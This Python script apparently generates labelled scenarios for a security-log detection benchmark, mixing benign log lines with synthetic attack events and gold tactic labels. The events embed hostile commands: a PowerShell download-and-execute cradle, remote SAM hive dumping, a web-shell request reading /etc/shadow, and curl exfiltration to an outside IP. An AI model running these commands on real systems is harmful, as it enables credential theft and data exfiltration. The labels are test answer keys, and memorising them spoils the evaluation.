from __future__ import annotations

import json
import shutil
from pathlib import Path
from typing import Any


def _copy_scenario(src: Path, dst: Path) -> None:
    if dst.exists():
        shutil.rmtree(dst)
    shutil.copytree(src, dst)


def _build_benign_background_pool(
    train_scenario: Path,
    *,
    max_per_file: int = 800,
    max_total: int = 12000,
) -> tuple[dict[str, dict[str, Any]], dict[str, list[str]], dict[str, str]]:
    gold = json.loads((train_scenario / "Label.json").read_text(encoding="utf-8"))
    gold_ids = set(gold.get("physical_id_set") or [])
    index = json.loads((train_scenario / "Label_Index.json").read_text(encoding="utf-8"))

    by_file: dict[str, list[tuple[int, str]]] = {}
    for pid, meta in index.items():
        if pid in gold_ids:
            continue
        fp = str(meta["filepath"])
        if fp.endswith((".xml", ".bash_history")):
            continue
        by_file.setdefault(fp, []).append((int(meta["linenumber"]), pid))

    selected_index: dict[str, dict[str, Any]] = {}
    selected_lines: dict[str, list[str]] = {}
    source_paths: dict[str, str] = {}
    total = 0

    for fp in sorted(by_file):
        if total >= max_total:
            break
        entries = sorted(by_file[fp])[:max_per_file]
        if not entries:
            continue
        rel = fp[5:] if fp.startswith("data/") else fp
        raw_path = train_scenario / "data" / rel
        if not raw_path.is_file():
            continue
        wanted_lines = {ln for ln, _ in entries}
        max_ln = max(wanted_lines)
        picked_text: dict[int, str] = {}
        with raw_path.open("r", encoding="utf-8", errors="replace") as handle:
            for idx, line in enumerate(handle, start=1):
                if idx in wanted_lines:
                    picked_text[idx] = line.rstrip("\r\n")
                if idx >= max_ln:
                    break
        new_lines: list[str] = []
        for ln, pid in entries:
            txt = picked_text.get(ln)
            if txt is None:
                continue
            new_lines.append(txt)
            selected_index[pid] = {"filepath": fp, "linenumber": len(new_lines)}
            total += 1
            if total >= max_total:
                break
        if new_lines:
            selected_lines[fp] = new_lines
            source_paths[fp] = str(raw_path)

    return selected_index, selected_lines, source_paths


def _write_scenario(
    dst: Path,
    index: dict[str, dict[str, Any]],
    files_lines: dict[str, list[str]],
    label: dict[str, Any],
) -> None:
    if dst.exists():
        shutil.rmtree(dst)
    dst.mkdir(parents=True, exist_ok=True)
    for fp, lines in files_lines.items():
        rel = fp[5:] if fp.startswith("data/") else fp
        out_path = dst / "data" / rel
        out_path.parent.mkdir(parents=True, exist_ok=True)
        out_path.write_text("\n".join(lines) + "\n", encoding="utf-8")
    (dst / "Label_Index.json").write_text(
        json.dumps(index, ensure_ascii=False, indent=2) + "\n",
        encoding="utf-8",
    )
    (dst / "Label.json").write_text(
        json.dumps(label, ensure_ascii=False, indent=2) + "\n",
        encoding="utf-8",
    )


def _merge_small_scenario_with_background(
    src: Path,
    dst: Path,
    bg_index: dict[str, dict[str, Any]],
    bg_lines: dict[str, list[str]],
) -> None:
    _copy_scenario(src, dst)
    idx = json.loads((dst / "Label_Index.json").read_text(encoding="utf-8"))
    for fp, lines in bg_lines.items():
        rel = fp[5:] if fp.startswith("data/") else fp
        out_path = dst / "data" / rel
        if out_path.exists():
            continue
        out_path.parent.mkdir(parents=True, exist_ok=True)
        out_path.write_text("\n".join(lines) + "\n", encoding="utf-8")
    for pid, meta in bg_index.items():
        if pid not in idx:
            fp = str(meta["filepath"])
            rel = fp[5:] if fp.startswith("data/") else fp
            if (dst / "data" / rel).exists():
                idx[pid] = meta
    (dst / "Label_Index.json").write_text(
        json.dumps(idx, ensure_ascii=False, indent=2) + "\n",
        encoding="utf-8",
    )


def _build_synthetic_multihost_lateral(
    dst: Path,
    bg_index: dict[str, dict[str, Any]],
    bg_lines: dict[str, list[str]],
) -> None:
    files_lines = {k: list(v) for k, v in bg_lines.items()}
    idx = dict(bg_index)

    def add_line(fp: str, pid: str, text: str) -> None:
        lines = files_lines.setdefault(fp, [])
        lines.append(text)
        idx[pid] = {"filepath": fp, "linenumber": len(lines)}

    add_line(
        "data/SENSOR-NET-01/dhcp.json",
        "pr-syn-lat-dhcp-1",
        json.dumps({"ts": 1704103000.0, "uid": "Cdhcp1", "client_addr": "10.30.10.21", "assigned_addr": "10.30.10.21", "host_name": "WKS-OPS-01"}),
    )
    add_line(
        "data/SENSOR-NET-01/dhcp.json",
        "pr-syn-lat-dhcp-2",
        json.dumps({"ts": 1704103001.0, "uid": "Cdhcp2", "client_addr": "10.30.10.50", "assigned_addr": "10.30.10.50", "host_name": "SRV-DB-02"}),
    )
    add_line(
        "data/WKS-OPS-01/ecar.json",
        "pr-syn-lat-01",
        json.dumps(
            {
                "timestamp_ms": 1704105000000,
                "hostname": "WKS-OPS-01.example.local",
                "object": "PROCESS",
                "action": "CREATE",
                "pid": 6120,
                "ppid": 1440,
                "principal": "alex.chen",
                "properties": {
                    "image_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "parent_image_path": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
                    "command_line": "powershell.exe -nop -w hidden -ep bypass -c \"IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.77/stage.ps1')\"",
                },
            }
        ),
    )
    add_line(
        "data/WKS-OPS-01/ecar.json",
        "pr-syn-lat-02",
        json.dumps(
            {
                "timestamp_ms": 1704105012000,
                "hostname": "WKS-OPS-01.example.local",
                "object": "PROCESS",
                "action": "CREATE",
                "pid": 6148,
                "ppid": 6120,
                "principal": "alex.chen",
                "properties": {
                    "image_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "parent_image_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "command_line": "powershell.exe Invoke-Command -ComputerName SRV-DB-02 -ScriptBlock { reg save hklm\\sam C:\\ProgramData\\sam.hiv }",
                },
            }
        ),
    )
    add_line(
        "data/WKS-OPS-01/ecar.json",
        "pr-syn-lat-03",
        json.dumps(
            {
                "timestamp_ms": 1704105014000,
                "hostname": "WKS-OPS-01.example.local",
                "object": "FLOW",
                "action": "CONNECT",
                "pid": 6148,
                "principal": "alex.chen",
                "properties": {
                    "image_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "src_ip": "10.30.10.21",
                    "src_port": "51234",
                    "dest_ip": "10.30.10.50",
                    "dest_port": "5985",
                },
            }
        ),
    )
    add_line(
        "data/SRV-DB-02/windows_event_security.xml",
        "pr-syn-lat-04",
        "<Event><System><EventID>4624</EventID><TimeCreated SystemTime='2024-01-01T10:30:15.000Z'/><Channel>Security</Channel><Computer>SRV-DB-02.example.local</Computer></System><EventData><Data Name='TargetUserName'>alex.chen</Data><Data Name='LogonType'>3</Data><Data Name='TargetLogonId'>0x7711aa</Data><Data Name='IpAddress'>::ffff:10.30.10.21</Data></EventData></Event>",
    )
    add_line(
        "data/SRV-DB-02/ecar.json",
        "pr-syn-lat-05",
        json.dumps(
            {
                "timestamp_ms": 1704105016000,
                "hostname": "SRV-DB-02.example.local",
                "object": "PROCESS",
                "action": "CREATE",
                "pid": 8410,
                "ppid": 720,
                "principal": "alex.chen",
                "properties": {
                    "image_path": "C:\\Windows\\System32\\wsmprovhost.exe",
                    "parent_image_path": "C:\\Windows\\System32\\svchost.exe",
                    "logon_id": "0x7711aa",
                },
            }
        ),
    )
    add_line(
        "data/SRV-DB-02/ecar.json",
        "pr-syn-lat-06",
        json.dumps(
            {
                "timestamp_ms": 1704105018000,
                "hostname": "SRV-DB-02.example.local",
                "object": "PROCESS",
                "action": "CREATE",
                "pid": 8455,
                "ppid": 8410,
                "principal": "alex.chen",
                "properties": {
                    "image_path": "C:\\Windows\\System32\\reg.exe",
                    "parent_image_path": "C:\\Windows\\System32\\wsmprovhost.exe",
                    "command_line": "reg save hklm\\sam C:\\ProgramData\\sam.hiv",
                },
            }
        ),
    )
    add_line(
        "data/SRV-DB-02/ecar.json",
        "pr-syn-lat-07",
        json.dumps(
            {
                "timestamp_ms": 1704105022000,
                "hostname": "SRV-DB-02.example.local",
                "object": "PROCESS",
                "action": "TERMINATE",
                "pid": 8455,
                "principal": "alex.chen",
                "properties": {
                    "image_path": "C:\\Windows\\System32\\reg.exe",
                },
            }
        ),
    )

    label = {
        "ta_physical_ids": {
            "TA0002": ["pr-syn-lat-01", "pr-syn-lat-02"],
            "TA0008": ["pr-syn-lat-02", "pr-syn-lat-03", "pr-syn-lat-04"],
            "TA0006": ["pr-syn-lat-06"],
        },
        "physical_id_set": [
            "pr-syn-lat-01",
            "pr-syn-lat-02",
            "pr-syn-lat-03",
            "pr-syn-lat-04",
            "pr-syn-lat-05",
            "pr-syn-lat-06",
            "pr-syn-lat-07",
        ],
        "storyline_attack_steps": {
            "S1": ["pr-syn-lat-01"],
            "S2": ["pr-syn-lat-02", "pr-syn-lat-03"],
            "S3": ["pr-syn-lat-04", "pr-syn-lat-05"],
            "S4": ["pr-syn-lat-06", "pr-syn-lat-07"],
        },
    }
    _write_scenario(dst, idx, files_lines, label)


def _build_synthetic_webshell_zeek_pivot(
    dst: Path,
    bg_index: dict[str, dict[str, Any]],
    bg_lines: dict[str, list[str]],
) -> None:
    files_lines = {k: list(v) for k, v in bg_lines.items()}
    idx = dict(bg_index)

    def add_line(fp: str, pid: str, text: str) -> None:
        lines = files_lines.setdefault(fp, [])
        lines.append(text)
        idx[pid] = {"filepath": fp, "linenumber": len(lines)}

    add_line(
        "data/SENSOR-NET-01/dhcp.json",
        "pr-syn-web-dhcp",
        json.dumps({"ts": 1704103000.0, "uid": "Cwebdhcp", "client_addr": "10.40.1.25", "assigned_addr": "10.40.1.25", "host_name": "WEB-DMZ-01"}),
    )
    add_line(
        "data/SENSOR-NET-01/http.json",
        "pr-syn-web-01",
        json.dumps(
            {
                "ts": 1704106000.0,
                "uid": "Cweb001",
                "id.orig_h": "203.0.113.88",
                "id.orig_p": 49122,
                "id.resp_h": "10.40.1.25",
                "id.resp_p": 80,
                "method": "GET",
                "host": "portal.corp.local",
                "uri": "/uploads/shell.php?cmd=id;cat+/etc/shadow",
                "status_code": 200,
                "user_agent": "curl/8.4.0",
            }
        ),
    )
    add_line(
        "data/WEB-DMZ-01/web_access.log",
        "pr-syn-web-02",
        '203.0.113.88 - - [01/Jan/2024:10:46:40 +0000] "GET /uploads/shell.php?cmd=id;cat+/etc/shadow HTTP/1.1" 200 1842 "-" "curl/8.4.0"',
    )
    add_line(
        "data/WEB-DMZ-01/ecar.json",
        "pr-syn-web-03",
        json.dumps(
            {
                "timestamp_ms": 1704106001000,
                "hostname": "WEB-DMZ-01.example.local",
                "object": "PROCESS",
                "action": "CREATE",
                "pid": 14020,
                "ppid": 2210,
                "principal": "www-data",
                "properties": {
                    "image_path": "/bin/sh",
                    "parent_image_path": "/usr/sbin/php-fpm8.2",
                    "command_line": "/bin/sh -c id; tar -czf /tmp/db_dump.tar.gz /etc/passwd /var/www/config.php",
                },
            }
        ),
    )
    add_line(
        "data/WEB-DMZ-01/ecar.json",
        "pr-syn-web-04",
        json.dumps(
            {
                "timestamp_ms": 1704106005000,
                "hostname": "WEB-DMZ-01.example.local",
                "object": "PROCESS",
                "action": "CREATE",
                "pid": 14035,
                "ppid": 14020,
                "principal": "www-data",
                "properties": {
                    "image_path": "/usr/bin/curl",
                    "parent_image_path": "/bin/sh",
                    "command_line": "curl -s -T /tmp/db_dump.tar.gz http://203.0.113.88:8080/upload",
                },
            }
        ),
    )
    add_line(
        "data/WEB-DMZ-01/ecar.json",
        "pr-syn-web-05",
        json.dumps(
            {
                "timestamp_ms": 1704106006000,
                "hostname": "WEB-DMZ-01.example.local",
                "object": "FLOW",
                "action": "CONNECT",
                "pid": 14035,
                "principal": "www-data",
                "properties": {
                    "image_path": "/usr/bin/curl",
                    "src_ip": "10.40.1.25",
                    "src_port": "44210",
                    "dest_ip": "203.0.113.88",
                    "dest_port": "8080",
                },
            }
        ),
    )
    add_line(
        "data/SENSOR-NET-01/conn.json",
        "pr-syn-web-06",
        json.dumps(
            {
                "ts": 1704106006.0,
                "uid": "Cexf001",
                "id.orig_h": "10.40.1.25",
                "id.orig_p": 44210,
                "id.resp_h": "203.0.113.88",
                "id.resp_p": 8080,
                "proto": "tcp",
                "service": "http",
                "orig_bytes": 5242880,
                "resp_bytes": 128,
                "conn_state": "SF",
            }
        ),
    )

    label = {
        "ta_physical_ids": {
            "TA0001": ["pr-syn-web-01", "pr-syn-web-02"],
            "TA0002": ["pr-syn-web-03", "pr-syn-web-04"],
            "TA0009": ["pr-syn-web-03"],
            "TA0010": ["pr-syn-web-04", "pr-syn-web-05", "pr-syn-web-06"],
        },
        "physical_id_set": [
            "pr-syn-web-01",
            "pr-syn-web-02",
            "pr-syn-web-03",
            "pr-syn-web-04",
            "pr-syn-web-05",
            "pr-syn-web-06",
        ],
        "storyline_attack_steps": {
            "S1": ["pr-syn-web-01", "pr-syn-web-02"],
            "S2": ["pr-syn-web-03"],
            "S3": ["pr-syn-web-04", "pr-syn-web-05", "pr-syn-web-06"],
        },
    }
    _write_scenario(dst, idx, files_lines, label)


def main() -> int:
    ext_root = Path("data/external/scenarios")
    out_root = Path("data/external/adapted_b_sim")
    train_bg = Path("train/uat4356")

    if not ext_root.is_dir() or not train_bg.is_dir():
        raise SystemExit("Requires data/external/scenarios and train/uat4356")

    bg_index, bg_lines, _ = _build_benign_background_pool(
        train_bg,
        max_per_file=500,
        max_total=8000,
    )

    if out_root.exists():
        shutil.rmtree(out_root)
    out_root.mkdir(parents=True, exist_ok=True)

    direct_copies = [
        ("cyberclear-sample-002", "ext-cc002-linpeas-auditd"),
        ("cyberclear-sample-006", "ext-cc006-nikto-web"),
        ("cyberclear-sample-011", "ext-cc011-ssh-bruteforce"),
        ("cyberclear-sample-015", "ext-cc015-systemd-persist"),
        ("cyberclear-sample-020", "ext-cc020-ps4104-shellcode"),
    ]
    for src_name, dst_name in direct_copies:
        _copy_scenario(ext_root / src_name, out_root / dst_name)

    bg_wrapped = [
        ("cyberclear-sample-003", "ext-cc003-shadow-with-bg"),
        ("cyberclear-sample-007", "ext-cc007-ransomware-with-bg"),
        ("cyberclear-sample-014", "ext-cc014-python-pty-with-bg"),
    ]
    for src_name, dst_name in bg_wrapped:
        _merge_small_scenario_with_background(
            ext_root / src_name,
            out_root / dst_name,
            bg_index,
            bg_lines,
        )

    _write_scenario(
        out_root / "ext-benign-zero-attack",
        bg_index,
        bg_lines,
        {"ta_physical_ids": {}, "physical_id_set": [], "storyline_attack_steps": {}},
    )
    _build_synthetic_multihost_lateral(out_root / "ext-multihost-winrm-sam", bg_index, bg_lines)
    _build_synthetic_webshell_zeek_pivot(out_root / "ext-webshell-zeek-exfil", bg_index, bg_lines)

    for d in sorted(out_root.iterdir()):
        idx_n = len(json.loads((d / "Label_Index.json").read_text(encoding="utf-8")))
        lbl = json.loads((d / "Label.json").read_text(encoding="utf-8"))
        print(
            f"{d.name:30} | total={idx_n:6d} | gold_ids={len(lbl['physical_id_set']):2d} | "
            f"steps={len(lbl['storyline_attack_steps']):2d} | tas={sorted(lbl['ta_physical_ids'])}"
        )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
